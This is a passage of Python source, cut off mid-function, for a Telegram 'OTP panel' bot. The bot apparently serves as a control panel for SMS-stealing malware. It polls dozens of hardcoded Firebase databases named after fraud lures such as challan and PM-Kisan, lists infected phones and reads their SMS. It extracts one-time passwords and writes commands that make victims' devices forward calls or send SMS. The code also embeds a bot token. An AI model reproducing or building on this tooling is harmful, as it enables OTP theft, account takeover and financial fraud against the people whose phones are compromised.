#!/usr/bin/env python3
"""
══════════════════════════════════════════════════════
        OTP PANEL BOT — ACCESS CONTROLLED EDITION
  Panel-wise Numbers + Access System + Emoji Names
══════════════════════════════════════════════════════
"""

import os
import re
import gc
import io
import csv
import time
import json
import sqlite3
import asyncio
import logging
import tempfile
from datetime import datetime, timedelta
from typing import Optional
import aiohttp
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, ReplyKeyboardMarkup, KeyboardButton
from telegram.error import Forbidden, TelegramError
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
)

logging.basicConfig(
    format="%(asctime)s — %(name)s — %(levelname)s — %(message)s",
    level=logging.WARNING,
)

# ═══════════════════════════════════════════════════════
#  PREMIUM CUSTOM EMOJI UI
#  Text: <tg-emoji emoji-id="...">fallback</tg-emoji>
#  Buttons: icon_custom_emoji_id via api_kwargs (PTB v21+)
# ═══════════════════════════════════════════════════════

PREMIUM_EMOJI_IDS: tuple[str, ...] = (
    # set 1
    "5224607267797606837",
    "5404561694510833322",
    "6206446249181189526",
    "5206318837489743801",
    "5235588635885054955",
    "6206479140040743133",
    "5440621591387980068",
    "5246772116543512028",
    "5253742260054409879",
    "5339233635620899144",
    "6206497372176913599",
    "6206404510689007446",
    "6204162490515855272",
    "5372849966689566579",
    "6206174450765796040",
    "5339286072876614251",
    # set 2
    "5467641505525016018",
    "6197411888553270114",
    "6122805733936342496",
    "6183633702187176982",
    "5193037303961920951",
    "6035239240625820254",
    "6091402470666279677",
    "5348227245599105972",
    "6305370152145787193",
    "5890937706803894250",
    "5310095671246733180",
    "5301276827782755360",
    "5292226786229236118",
    "6292050745596315294",
    "6203911118964924015",
    "5326049357332513437",
    "5355051922862653659",
    "6118385795976930086",
    "5422737811423918818",
    "5278454020111887994",
    # set 3
    "5359454053887670307",
    "5422694848866061927",
    "5764869176736880220",
    "5323657378376222067",
    "6097974883025688046",
    "6321192055750009250",
    "5773659712071409251",
    "5422844365267565429",
    # set 4
    "6172503852785342178",
    "6129812419028982717",
    "6235459831302460476",
    "5379999674193172777",
    "5197269100878907942",
    "5249231689695115145",
    "6026092115631543342",
    "5425124408786197150",
    "5258513401784573443",
    "5453965363286925977",
    "5895476993314524652",
    "4958485609464202497",
    "5985796637971191405",
    "5303416490295304868",
    # set 5
    "6073371665381724173",
    "6289520593247149042",
    "6239867227957370986",
    "5830118307012809907",
    "5827746750626011046",
    "5830014450408626106",
    "5827887286250904061",
    "5830446884895856370",
    "5830425143771403593",
    "5830246889743716890",
)

# Semantic slots → index into PREMIUM_EMOJI_IDS (owner pack order)
E = {
    "spark":   0,   # titles / OTP panel
    "online":  1,
    "offline": 2,
    "phone":   3,
    "search":  4,
    "panel":   5,
    "admin":   6,
    "grant":   7,
    "revoke":  8,
    "ban":     9,
    "refresh": 10,
    "star":    11,
    "pin":     12,
    "otp":     13,
    "msg":     14,
    "close":   15,
    "ok":      16,
    "warn":    17,
    "fire":    18,
    "crown":   19,
    "bolt":    20,
    "gear":    21,
    "user":    22,
    "db":      23,
    "clock":   24,
    "copy":    25,
    "send":    26,
    "call":    27,
    "info":    28,
    "back":    29,
    "next":    30,
    "prev":    31,
    "list":    32,
    "lock":    33,
    "unlock":  34,
    "mod":     35,
}


def eid(slot: str) -> str:
    """Resolve semantic slot → custom emoji id string."""
    idx = E.get(slot, 0)
    if idx >= len(PREMIUM_EMOJI_IDS):
        idx = 0
    return PREMIUM_EMOJI_IDS[idx]


def pe(slot: str, fallback: str = "✨") -> str:
    """HTML premium emoji for message text (parse_mode=HTML)."""
    return f'<tg-emoji emoji-id="{eid(slot)}">{fallback}</tg-emoji>'


def btn(text: str, callback_data: str, icon_slot: Optional[str] = None, **extra) -> InlineKeyboardButton:
    """Inline button; optional premium icon via api_kwargs (PTB 21+/22)."""
    kwargs = dict(extra)
    if icon_slot:
        kwargs["api_kwargs"] = {"icon_custom_emoji_id": eid(icon_slot)}
    return InlineKeyboardButton(text, callback_data=callback_data, **kwargs)


# ═══════════════════════════════════════════════════════
#  CONFIG
# ═══════════════════════════════════════════════════════

DEFAULT_DATABASES = {
    "👑 BOSS_R1": "https://rexxx-4c7a7-default-rtdb.firebaseio.com",
    "👑 BOSS_R2": "https://runjun-master-panel-default-rtdb.firebaseio.com",
    "⚡ ALPHA_A2": "https://rto9-d2b33-default-rtdb.firebaseio.com",
    "🔥 ALPHA_A5": "https://challan-758d1-default-rtdb.asia-southeast1.firebasedatabase.app",
    "⚔️ ALPHA_A12": "https://fir-1fa16-default-rtdb.firebaseio.com",
    "🎯 ALPHA_A19": "https://u40179853-987df-default-rtdb.firebaseio.com",
    "🔫 ALPHA_A21": "https://u62803313-e54bc-default-rtdb.firebaseio.com",
    "🦾 ALPHA_A24": "https://u67583339-bf0c1-default-rtdb.firebaseio.com",
    "🏹 ALPHA_A27": "https://u8208372-ad1d1-default-rtdb.firebaseio.com",
    "🌪 ALPHA_A29": "https://u25428732-91bd9-default-rtdb.firebaseio.com",
    "💥 ALPHA_A31": "https://u72749819-fa563-default-rtdb.firebaseio.com",
    "🩸 ALPHA_A32": "https://u24143844-c1b11-default-rtdb.firebaseio.com",
    "👹 ALPHA_A33": "https://u72328193-47b68-default-rtdb.firebaseio.com",
    "🎭 ALPHA_A34": "https://u58325342-dffc0-default-rtdb.firebaseio.com",
    "⛓ ALPHA_A35": "https://u75887828-b5a63-default-rtdb.firebaseio.com",
    "🧿 ALPHA_A36": "https://u24153206-5eef6-default-rtdb.firebaseio.com",
    "💵 MAFIA_M7": "https://rto-47-b39f4-default-rtdb.firebaseio.com",
    "💰 MAFIA_M15_1": "https://chfjfj-c2857-default-rtdb.firebaseio.com",
    "💎 MAFIA_M15_2": "https://ai-rto-9-default-rtdb.firebaseio.com",
    "✨ VIP_EXTRA": "https://s85138920-87594-default-rtdb.firebaseio.com",
    "📦 FORTY_DATA": "https://fortydata-fee65-default-rtdb.firebaseio.com",
    "📡 FPRO_INDUS": "https://fpro3indus-default-rtdb.firebaseio.com",
    "🚨 JAMTARA_181": "https://jamtara181-default-rtdb.firebaseio.com",
    "🛸 PMS_JDJ": "https://pmsjdj-default-rtdb.firebaseio.com",
    "💻 MY_CARRY": "https://cs6mycarry68jh-default-rtdb.firebaseio.com",
    "🃏 RANDI_RONA": "https://randi-rona-81876-default-rtdb.firebaseio.com",
    "🚔 RTO_CHALLAN_A": "https://rtochallan-8579d-default-rtdb.firebaseio.com",
    "🛑 RTO_CHALLAN_B": "https://rtochallan8-default-rtdb.firebaseio.com",
    "🐾 JAMTARA_140": "https://jamtara140-73bf7-default-rtdb.firebaseio.com",
    "🔮 GGGGGG_NODE": "https://gggggg-979bd-default-rtdb.firebaseio.com",
    "🟣 CSFORME_DC64A": "https://csforme-dc64a-default-rtdb.firebaseio.com",
    "🔵 SANJEE_9918A": "https://sanjee-9918a-default-rtdb.firebaseio.com",
    "🟤 BITTU_2D39E": "https://bittu-2d39e-default-rtdb.firebaseio.com",
    "😈 DEMON_4": "https://demon-4-default-rtdb.firebaseio.com",
    "🐕 DOGLA_DE225": "https://dogla-de225-default-rtdb.firebaseio.com",
    "🎲 RANDO_ACF5A": "https://rando-acf5a-default-rtdb.firebaseio.com",
    "🅰️ AAAA_B3749": "https://aaaa-b3749-default-rtdb.firebaseio.com",
    "🧩 AJAY_33C1B": "https://ajay-33c1b-default-rtdb.firebaseio.com",
    "🌾 PM_KISAN_13GFH": "https://pm-kisan-13gfh-default-rtdb.firebaseio.com",
    "6️⃣ SERVER_6_42C3B": "https://server-6-42c3b-default-rtdb.firebaseio.com",
    "🌱 PM_KISHAN_23GUG": "https://pm-kishan-23gug-default-rtdb.firebaseio.com",
    "🔛 GO_ONE_1B6B2": "https://go-one-1b6b2-default-rtdb.firebaseio.com",
    "♻️ RC_39_15": "https://rc-39-15-default-rtdb.firebaseio.com",
    "📋 PANEL_WALA_V70": "https://panel-wala-v70-default-rtdb.firebaseio.com",
    "🌀 UDKUDJUDJ": "https://udkudjudj-default-rtdb.firebaseio.com",
    "🌐 YOURFIREBASE": "https://yourfirebase-default-rtdb.firebaseio.com",
    "👨 RAJ254346KUMAR": "https://raj254346kumar-84033-default-rtdb.firebaseio.com",
    "📋 PANEL_WALA_V11": "https://panel-wala-v11-default-rtdb.firebaseio.com",
    "🦀 CRAXS_4C542": "https://craxs-4c542-default-rtdb.firebaseio.com",
    "⛓ U75887828_B5A63": "https://u75887828-b5a63-default-rtdb.firebaseio.com",
    "👁 AJNA_20FC4": "https://ajna-20fc4-default-rtdb.firebaseio.com",
    "🙏 RAMESHWAR_7OKT": "https://rameshwar-7okt-default-rtdb.firebaseio.com",
    "📱 MYAPP_8228A": "https://myapp-8228a-default-rtdb.firebaseio.com",
    "🏆 E5TURNAMENT2": "https://e5turnament2-default-rtdb.firebaseio.com",
    "🌊 RAKI143AA": "https://raki143aa-default-rtdb.firebaseio.com",
    "🚗 RTO91_2B27F": "https://rto91-2b27f-default-rtdb.firebaseio.com",
    "😫 PAINISLV": "https://painislv-default-rtdb.firebaseio.com",
    "⚡ STROM_90E84": "https://strom-90e84-default-rtdb.firebaseio.com",
    "🍆 LODA_5029E": "https://loda-5029e-default-rtdb.firebaseio.com",
    "⚓ ANKUR_2511F": "https://ankur-2511f-default-rtdb.firebaseio.com",
    "🔷 U62751482_F5B46": "https://u62751482-f5b46-default-rtdb.firebaseio.com",
    "🔥 FIR_27C9E": "https://fir-27c9e-default-rtdb.firebaseio.com",
    "☁️ KUMARLIVE1": "https://kumarlive1-default-rtdb.firebaseio.com",
}

DATABASES = dict(DEFAULT_DATABASES)

POLL_INTERVAL  = 15
SMS_LIMIT      = 10
DB_CONCURRENCY = 50

# ── CHANGED: new bot token ──────────────────────────────
TOKEN          = "9283510059:AAEY_UhdQ6YH4BBWNrjGiaUqtEDNVUDrz2o"

# ── BOT_USERNAME unused — left as comment ──────────────
# BOT_USERNAME   = "Otp4y545bot"

DB_FILE        = "bot_database.json"

# ── CHANGED: new admin id ──────────────────────────────
ADMIN_IDS: set[int] = {
    8695946179,
}

# ── MODS: grant/revoke/ban only — no DB / config edit ──
MOD_IDS: set[int] = set()

# ── GC IDs — set via /setbackup and /setlogs commands ──
BACKUP_CHAT_ID:      int = 0   # pvt GC for auto backups
LOGS_CHAT_ID:        int = 0   # pvt GC for event logs
BACKUP_INTERVAL_MIN: int = 60  # default interval, overridable

# ═══════════════════════════════════════════════════════
#  GLOBAL STATE
# ═══════════════════════════════════════════════════════

seen_ids: set[str] = set()
MAX_SEEN_IDS = 50000
first_run: bool = True
_main_app: Optional[Application] = None
_http_session: Optional[aiohttp.ClientSession] = None

all_users: dict[int, dict] = {}
pending_action: dict[int, dict] = {}
user_cooldowns: dict[int, float] = {}
chats_registry: set[int] = set()

allowed_users: set[int] = set()
ADMIN_ONLY_TAGS: set[str] = set()
user_focus: dict[int, str] = {}
user_page: dict[int, int] = {}
GLOBAL_DEVICE_CACHE: dict[str, list] = {}
pending_kw_confirm: dict[int, str] = {}

# ── NEW: Pinned devices per user ────────────────────────
user_pinned: dict[int, set] = {}

# ── NEW: OTP search history per user ────────────────────
user_otp_history: dict[int, list] = {}
OTP_HISTORY_MAX = 20

# ── NEW: Device nicknames (admin-set) ───────────────────
device_nicknames: dict[str, str] = {}

# ── NEW: Bulk revoke selection per admin ────────────────
bulk_revoke_sel: dict[int, set] = {}

# ── UX prefs: compact list mode + favorite panels ───────
# user_id -> {"compact": bool, "fav_panels": [tag, ...]}
user_prefs: dict[int, dict] = {}

# ── MAINTENANCE MODE ────────────────────────────────────
MAINTENANCE_MODE: bool = False
MAINTENANCE_MSG:  str  = "🔧 Bot maintenance mode mein hai. Thodi der mein wapas aayega."

# ── PENDING IMPORT FORMAT ───────────────────────────────
pending_import_format: dict[int, str] = {}   # chat_id → "json"|"sqlite"|"csv"|"mongo"

# ── WELCOME MEDIA ────────────────────────────────────────
# Stored as dict: {type, file_id, caption, enabled}
# type: "photo" | "video" | "animation" | "sticker" | "audio" | "document"
WELCOME_MEDIA: dict = {
    "enabled":  True,
    "type":     None,       # None = text-only mode
    "file_id":  None,
    "caption":  (
        "✨ <b>OTP PANEL</b> ✨\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "Welcome, <b>{name}</b>! 👋\n\n"
        "⚡ System online.\n"
        "📡 All panels ready.\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "Use the menu below to get started."
    ),
}
# Per-user media overrides: {user_id(int): {type, file_id, caption, enabled}}
USER_WELCOME_MEDIA: dict[int, dict] = {}

# State: waiting for admin to send media for setwelcome
# Value: None → default media, int → target user_id override
pending_setwelcome: dict[int, Optional[int]] = {}  # admin_chat_id → target_user_id or None

# ═══════════════════════════════════════════════════════
#  ACCESS CONTROL HELPERS
# ═══════════════════════════════════════════════════════

def has_access(user_id: int) -> bool:
    return user_id in ADMIN_IDS or user_id in MOD_IDS or user_id in allowed_users

def is_super(user_id: int) -> bool:
    """Full admin — DB edit, export, welcome, maintenance, mod manage."""
    return user_id in ADMIN_IDS

def is_mod(user_id: int) -> bool:
    """Mod or super — grant/revoke/ban/user list."""
    return user_id in ADMIN_IDS or user_id in MOD_IDS

def is_under_maintenance(user_id: int) -> bool:
    """Returns True if maintenance is on AND user is not staff."""
    return MAINTENANCE_MODE and not is_mod(user_id)

def grant_access(user_id: int) -> None:
    allowed_users.add(user_id)
    save_data()

def revoke_access(user_id: int) -> None:
    allowed_users.discard(user_id)
    save_data()

def get_prefs(user_id: int) -> dict:
    p = user_prefs.setdefault(user_id, {"compact": False, "fav_panels": []})
    if "compact" not in p:
        p["compact"] = False
    if "fav_panels" not in p:
        p["fav_panels"] = []
    return p

def fmt_activity(ts: int) -> str:
    """Human last-activity from device timestamp (ms or s)."""
    if not ts:
        return "—"
    try:
        t = float(ts)
        if t > 1e11:
            t /= 1000
        if t <= 0:
            return "—"
        delta = int(time.time() - t)
        if delta < 0:
            return "now"
        if delta < 60:
            return f"{delta}s"
        if delta < 3600:
            return f"{delta // 60}m"
        if delta < 86400:
            return f"{delta // 3600}h"
        return f"{delta // 86400}d"
    except Exception:
        return "—"

# ═══════════════════════════════════════════════════════
#  DATA SAVING & LOADING
# ═══════════════════════════════════════════════════════

def save_data():
    try:
        data_to_dump = {
            "all_users": all_users,
            "DATABASES": DATABASES,
            "allowed_users": list(allowed_users),
            "admin_only_tags": list(ADMIN_ONLY_TAGS),
            "mod_ids": list(MOD_IDS),
            "welcome_media": WELCOME_MEDIA,
            "user_welcome_media": {str(k): v for k, v in USER_WELCOME_MEDIA.items()},
            "user_pinned": {str(k): list(v) for k, v in user_pinned.items()},
            "user_otp_history": {str(k): v for k, v in user_otp_history.items()},
            "device_nicknames": device_nicknames,
            "user_prefs": {str(k): v for k, v in user_prefs.items()},
        }
        with open(DB_FILE, "w") as f:
            json.dump(data_to_dump, f, indent=4)
    except Exception as e:
        tlog(f"Save Data Error: {e}")

def load_data():
    global all_users, DATABASES, allowed_users, ADMIN_ONLY_TAGS, WELCOME_MEDIA, USER_WELCOME_MEDIA
    global user_pinned, user_otp_history, device_nicknames, MOD_IDS, user_prefs
    DATABASES = dict(DEFAULT_DATABASES)
    if os.path.exists(DB_FILE):
        try:
            with open(DB_FILE, "r") as f:
                data = json.load(f)
                loaded_users = data.get("all_users", {})
                for k, v in loaded_users.items():
                    all_users[int(k)] = v
                saved_dbs = data.get("DATABASES", {})
                if saved_dbs:
                    merged = dict(DEFAULT_DATABASES)
                    merged.update(saved_dbs)
                    merged.pop("☠️ ALPHA_A23", None)
                    merged.pop("🔢 RND12_17508", None)
                    DATABASES = merged
                saved_allowed = data.get("allowed_users", [])
                allowed_users = set(int(u) for u in saved_allowed)
                ADMIN_ONLY_TAGS = set(data.get("admin_only_tags", []))
                MOD_IDS = set(int(u) for u in data.get("mod_ids", []) if str(u).isdigit() or isinstance(u, int))
                MOD_IDS -= ADMIN_IDS  # super always wins
                saved_wm = data.get("welcome_media")
                if isinstance(saved_wm, dict):
                    WELCOME_MEDIA.update(saved_wm)
                saved_uwm = data.get("user_welcome_media", {})
                USER_WELCOME_MEDIA = {int(k): v for k, v in saved_uwm.items() if isinstance(v, dict)}
                for k, v in data.get("user_pinned", {}).items():
                    user_pinned[int(k)] = set(v)
                for k, v in data.get("user_otp_history", {}).items():
                    user_otp_history[int(k)] = v
                device_nicknames.update(data.get("device_nicknames", {}))
                for k, v in data.get("user_prefs", {}).items():
                    if isinstance(v, dict):
                        user_prefs[int(k)] = v
        except Exception as e:
            tlog(f"Load Data Error: {e}")

async def auto_save_loop():
    while True:
        await asyncio.sleep(60)
        save_data()

# ═══════════════════════════════════════════════════════
#  ANTI-SPAM
# ═══════════════════════════════════════════════════════

def is_spamming(user_id: int) -> bool:
    if is_mod(user_id):
        return False
    now = time.time()
    last_click = user_cooldowns.get(user_id, 0)
    if now - last_click < 0.5:
        return True
    user_cooldowns[user_id] = now
    return False

def tlog(msg: str) -> None:
    t = datetime.now().strftime("%I:%M:%S %p")
    print(f"[{t}]  {msg}", flush=True)

def q(text: str) -> str:
    """Wrap bot message in Telegram blockquote format."""
    return f"<blockquote>{text}</blockquote>"

async def log_event(event_type: str, text: str) -> None:
    """Send structured log to LOGS_CHAT_ID. Never raises."""
    if not LOGS_CHAT_ID or not _main_app:
        return
    ts = datetime.now().strftime("%d %b %Y %I:%M:%S %p")
    icons = {
        "JOIN":      "👤",
        "GRANT":     "✅",
        "REVOKE":    "❌",
        "REFERRAL":  "🔗",
        "ADMIN":     "🛡",
        "DB_ADD":    "📡",
        "DB_REMOVE": "🗑",
        "BAN":       "🚫",
    }
    icon = icons.get(event_type, "📋")
    msg = (
        f"<blockquote>"
        f"{icon} <b>[{event_type}]</b>\n"
        f"🕐 {ts}\n"
        f"{text}"
        f"</blockquote>"
    )
    try:
        await _main_app.bot.send_message(
            LOGS_CHAT_ID, msg, parse_mode="HTML",
            read_timeout=5, write_timeout=5
        )
    except Exception as e:
        tlog(f"Log event error: {e}")

# ═══════════════════════════════════════════════════════
#  FIREBASE HELPERS
# ═══════════════════════════════════════════════════════

_FB_TIMEOUT = aiohttp.ClientTimeout(total=4, connect=2)

async def _get_session() -> aiohttp.ClientSession:
    global _http_session
    if _http_session is None or _http_session.closed:
        connector = aiohttp.TCPConnector(limit=100, ttl_dns_cache=300, keepalive_timeout=30)
        _http_session = aiohttp.ClientSession(connector=connector, timeout=_FB_TIMEOUT)
    return _http_session

async def fb_get(path: str, base: str) -> Optional[dict]:
    try:
        session = await _get_session()
        url = f"{base}/{path}.json" if path else f"{base}/.json"
        async with session.get(url) as r:
            if r.status != 200: return None
            data = await r.json(content_type=None)
            return data if isinstance(data, dict) else None
    except Exception:
        return None

async def fb_keys(path: str, base: str) -> list[str]:
    try:
        session = await _get_session()
        url = f"{base}/{path}.json?shallow=true" if path else f"{base}/.json?shallow=true"
        async with session.get(url) as r:
            if r.status != 200: return []
            data = await r.json(content_type=None)
            return list(data.keys()) if isinstance(data, dict) else []
    except Exception:
        return []

async def fb_patch(path: str, payload: dict, base: str) -> bool:
    try:
        session = await _get_session()
        async with session.patch(f"{base}/{path}.json", json=payload) as r:
            return r.status == 200
    except Exception:
        return False

# ═══════════════════════════════════════════════════════
#  UTILITY FUNCTIONS
# ═══════════════════════════════════════════════════════

def html_escape(text: str) -> str:
    return text.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def fmt_num(n: str) -> str:
    c = re.sub(r"\D", "", n)
    if c.startswith("91") and len(c) == 12: return f"+{c}"
    if len(c) == 10: return f"+91{c}"
    if len(c) > 4: return f"+{c}"
    return c

OTP_PATTERNS = [
    re.compile(r"OTP[^\d]*(\d{4,8})",        re.IGNORECASE),
    re.compile(r"code[^\d]*(\d{4,8})",       re.IGNORECASE),
    re.compile(r"password[^\d]*(\d{4,8})",   re.IGNORECASE),
    re.compile(r"\b(\d{6})\b"),
    re.compile(r"\b(\d{4})\b"),
]

def extract_otp(text: str) -> Optional[str]:
    for pat in OTP_PATTERNS:
        m = pat.search(text)
        if m: return m.group(1)
    return None

def parse_battery(val) -> int:
    if isinstance(val, (int, float)): return int(val)
    if isinstance(val, str):
        digits = re.sub(r"\D", "", val)
        return int(digits) if digits else 0
    return 0

def parse_status_str(val) -> str:
    if not val: return "offline"
    return "online" if str(val).lower() == "online" else "offline"

def parse_status_bool(val) -> str:
    return "online" if val is True else "offline"

def sms_date(sms: dict) -> str:
    date_str = sms.get("date") or sms.get("receivedDate") or sms.get("recivedDate")
    if date_str: return date_str
    if sms.get("timestamp"):
        try:
            ts = float(sms["timestamp"])
            if ts > 1e11: ts /= 1000
            return datetime.fromtimestamp(ts).strftime("%d %b %Y %I:%M %p")
        except: pass
    return "N/A"

def seen_key(device_id: str, k: str) -> str:
    return f"{device_id}/{k}"

async def write_call_forward(device, forward_to: str) -> bool:
    if device.sms_path.endswith("receivedSms"):
        payload = {"callForwardingEnabled": True, "forwardToNumber": forward_to, "simSlotIndex": 0}
        ok = await fb_patch(f"{device.id}/callForwarding", payload, device.base_url)
    else:
        payload = {"callForward": forward_to, "timestamp": int(time.time() * 1000), "status": "pending"}
        ok = await fb_patch(f"device_commands/{device.id}", payload, device.base_url)
    return ok

async def write_send_sms(device, to: str, body: str) -> bool:
    if device.sms_path.endswith("receivedSms"):
        payload = {"message": body, "targetNumber": to, "simSlot": 0}
        ok = await fb_patch(f"{device.id}/sendSms", payload, device.base_url)
    else:
        payload = {"sendSms": {"to": to, "body": body}, "timestamp": int(time.time() * 1000), "status": "pending"}
        ok = await fb_patch(f"device_commands/{device.id}", payload, device.base_url)
    return ok

# ═══════════════════════════════════════════════════════
#  DATA CLASSES & ASYNC FIREBASE ENGINE
# ═══════════════════════════════════════════════════════

PAGE_SIZE = 20

class Device:
    __slots__ = (
        "id", "name", "status", "battery", "timestamp",
        "numbers", "device_info", "sms_path", "base_url", "db_tag"
    )
    def __init__(self, id, name, status, battery, timestamp, numbers, device_info, sms_path, base_url, db_tag):
        self.id = id; self.name = name; self.status = status
        self.battery = battery; self.timestamp = timestamp; self.numbers = numbers
        self.device_info = device_info; self.sms_path = sms_path
        self.base_url = base_url; self.db_tag = db_tag

async def fetch_db_data(tag: str, url: str) -> list[Device]:
    devices_list = []
    added_set = set()
    try:
        root_keys, sim_all, device_info_all, user_data_all, clients_all = await asyncio.gather(
            fb_keys("", url),
            fb_get("All_Users/simDetails", url),
            fb_get("All_Users/Data/DeviceInfo", url),
            fb_get("user_data", url),
            fb_get("clients", url),
        )
        if sim_all and isinstance(sim_all, dict):
            info_all = device_info_all or {}
            for dev_id, sim in sim_all.items():
                if dev_id in added_set: continue
                added_set.add(dev_id)
                info = info_all.get(dev_id) or {}
                nums = []
                for field in ("sim1Number", "sim2Number"):
                    n = (sim or {}).get(field, "")
                    if n and len(re.sub(r"\D", "", str(n))) > 4: nums.append(fmt_num(str(n)))
                model = info.get("DeviceModel") or info.get("Brand") or f"Device-{dev_id[:6]}"
                devices_list.append(Device(
                    id=dev_id, name=model, status=parse_status_str(info.get("Status")),
                    battery=parse_battery(info.get("Battery")), timestamp=int(info.get("currentTimeMillis") or 0),
                    numbers=nums, device_info=f"Model: {model}\nBrand: {info.get('Brand','')}\nDevice ID: {dev_id}",
                    sms_path=f"All_Users/sms/{dev_id}", base_url=url, db_tag=tag
                ))
        if user_data_all and isinstance(user_data_all, dict):
            for dev_id, data in user_data_all.items():
                if dev_id in added_set or not isinstance(data, dict): continue
                added_set.add(dev_id)
                nums = []
                for field in ("numberSim1", "numberSim2", "mobNo"):
                    n = data.get(field, "")
                    if n and len(re.sub(r"\D", "", str(n))) > 4: nums.append(fmt_num(str(n)))
                devices_list.append(Device(
                    id=dev_id, name=data.get("d_name") or f"Device-{dev_id[:6]}",
                    status=parse_status_str(data.get("status")), battery=parse_battery(data.get("battery")),
                    timestamp=int(data.get("timestamp") or 0), numbers=nums,
                    device_info=data.get("Device_info") or f"Device ID: {dev_id}",
                    sms_path=f"user_sms/{dev_id}", base_url=url, db_tag=tag
                ))
        if clients_all and isinstance(clients_all, dict):
            for dev_id, client in clients_all.items():
                if dev_id in added_set or not isinstance(client, dict): continue
                nums = []
                mob = client.get("mobNo") or ""
                if mob and len(re.sub(r"\D", "", mob)) > 5: nums.append(fmt_num(mob))
                elif client.get("sims") and isinstance(client["sims"], list) and client["sims"]:
                    ph = (client["sims"][0] or {}).get("phoneNumber") or ""
                    if ph and len(re.sub(r"\D", "", ph)) > 5: nums.append(fmt_num(ph))
                if not nums and not client.get("modelName"): continue
                added_set.add(dev_id)
                model = client.get("modelName") or f"Device-{dev_id[:6]}"
                devices_list.append(Device(
                    id=dev_id, name=model, status=parse_status_bool(client.get("status")),
                    battery=parse_battery(client.get("battery")), timestamp=0, numbers=nums,
                    device_info=f"Model: {model}\nDevice ID: {dev_id}",
                    sms_path=f"All_Users/sms/{dev_id}", base_url=url, db_tag=tag
                ))
        if root_keys:
            type4_keys = [k for k in root_keys if len(k) == 16 and re.match(r"^[0-9a-fA-F]+$", k)]
            if type4_keys:
                async def fetch_t4(k):
                    return k, await fb_get(f"{k}/deviceInfo", url), await fb_get(f"{k}/simInfo", url), await fb_get(f"{k}/heartbeat", url)
                t4results = await asyncio.gather(*(fetch_t4(k) for k in type4_keys))
                for k, info, sim, hb in t4results:
                    if not isinstance(info, dict) or k in added_set: continue
                    added_set.add(k)
                    nums = []
                    if isinstance(sim, dict):
                        for sim_v in sim.values():
                            if isinstance(sim_v, dict):
                                n = sim_v.get("number", "")
                                if n and len(re.sub(r"\D", "", n)) > 4: nums.append(fmt_num(str(n)))
                    model = info.get("model") or info.get("brand") or f"Device-{k[:6]}"
                    ts = int(hb) if isinstance(hb, (int, float)) else 0
                    status = "online" if ts and (time.time() * 1000 - ts) < 300000 else "offline"
                    devices_list.append(Device(
                        id=k, name=model, status=status, battery=0, timestamp=ts, numbers=nums,
                        device_info=f"Model: {model}\nDevice ID: {k}", sms_path=f"{k}/receivedSms", base_url=url, db_tag=tag
                    ))
    except Exception:
        pass
    return devices_list

async def get_all_devices(is_admin: bool = True) -> list[Device]:
    devices = []
    for tag in DATABASES.keys():
        if not is_admin and tag in ADMIN_ONLY_TAGS:
            continue
        devices.extend(GLOBAL_DEVICE_CACHE.get(tag, []))
    unique_devices = {}
    for d in devices:
        if d.id not in unique_devices: unique_devices[d.id] = d
    dev_list = list(unique_devices.values())
    dev_list.sort(key=lambda d: (0 if d.status == "online" else 1, 0 if d.numbers else 1, -d.timestamp))
    return dev_list

async def get_panel_devices(tag: str, is_admin: bool = True) -> list[Device]:
    if not is_admin and tag in ADMIN_ONLY_TAGS:
        return []
    devices = list(GLOBAL_DEVICE_CACHE.get(tag, []))
    devices.sort(key=lambda d: (0 if d.status == "online" else 1, 0 if d.numbers else 1, -d.timestamp))
    return devices

async def get_device_sms(device: Device, limit: int = SMS_LIMIT) -> list[dict]:
    data = await fb_get(device.sms_path, device.base_url)
    if not data: return []
    entries = [{"_key": k, **v} for k, v in data.items() if isinstance(v, dict)]
    entries.sort(key=lambda s: int(s.get("timestamp") or 0), reverse=True)
    return entries[:limit]

# ═══════════════════════════════════════════════════════
#  MESSAGE BUILDERS & UI
# ═══════════════════════════════════════════════════════

def get_reply_menu(user_id: int = 0, is_admin: bool = False) -> ReplyKeyboardMarkup:
    staff = is_admin or is_mod(user_id)
    keys = [
        [KeyboardButton("◈ SEARCH NUM"), KeyboardButton("◈ DEVICES")],
        [KeyboardButton("◈ RECENT OTPs"), KeyboardButton("◈ OTP HISTORY")],
        [KeyboardButton("◈ ALL PANELS"), KeyboardButton("◈ PANEL STATUS")],
        [KeyboardButton("◈ KEYWORD SEARCH"), KeyboardButton("◈ NUMBER SEARCH")],
        [KeyboardButton("📌 PINNED"), KeyboardButton("⭐ FAV PANELS")],
        [KeyboardButton("◻ COMPACT" if not get_prefs(user_id).get("compact") else "◼ NORMAL")],
    ]
    if staff:
        keys.append([KeyboardButton("◈ BULK SEARCH"), KeyboardButton("◈ BOT STATUS")])
        keys.append([KeyboardButton("⬡ ADMIN PANEL")])
    return ReplyKeyboardMarkup(keys, resize_keyboard=True)

def device_label(d: Device) -> str:
    return " & ".join(d.numbers) if d.numbers else f"{d.name} ({d.id[:8]})"

def device_list_header(devices: list[Device], page: int = 0, compact: bool = False) -> str:
    online = sum(1 for d in devices if d.status == "online")
    total_pages = max(1, (len(devices) + PAGE_SIZE - 1) // PAGE_SIZE)
    mode = "compact" if compact else "normal"
    return (
        f"{pe('spark','✨')} <b>OTP PANEL</b> {pe('spark','✨')} · {mode}\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"{pe('online','🟢')} Online: {online}   {pe('offline','🔴')} Offline: {len(devices)-online}\n"
        f"{pe('phone','📱')} Total: {len(devices)} · 📄 {page + 1}/{total_pages}\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"Number type karo → live search · ya select:"
    )

def device_list_keyboard(devices: list[Device], page: int = 0, compact: bool = False) -> InlineKeyboardMarkup:
    total_pages = max(1, (len(devices) + PAGE_SIZE - 1) // PAGE_SIZE)
    page = max(0, min(page, total_pages - 1))
    rows = []
    for d in devices[page * PAGE_SIZE : (page + 1) * PAGE_SIZE]:
        icon = "🟢" if d.status == "online" else "🔴"
        act = fmt_activity(d.timestamp)
        slot = "online" if d.status == "online" else "offline"
        if compact:
            core = d.numbers[0] if d.numbers else d.name[:14]
            lbl = f"{icon} {core} · {act}"
        else:
            core = f"[{d.db_tag}] {d.numbers[0]}" if d.numbers else f"[{d.db_tag}] {d.name}"
            lbl = f"{icon} 📱 {core} · ⏱ {act}"
        rows.append([btn(lbl, f"sel:{d.id}", icon_slot=slot)])
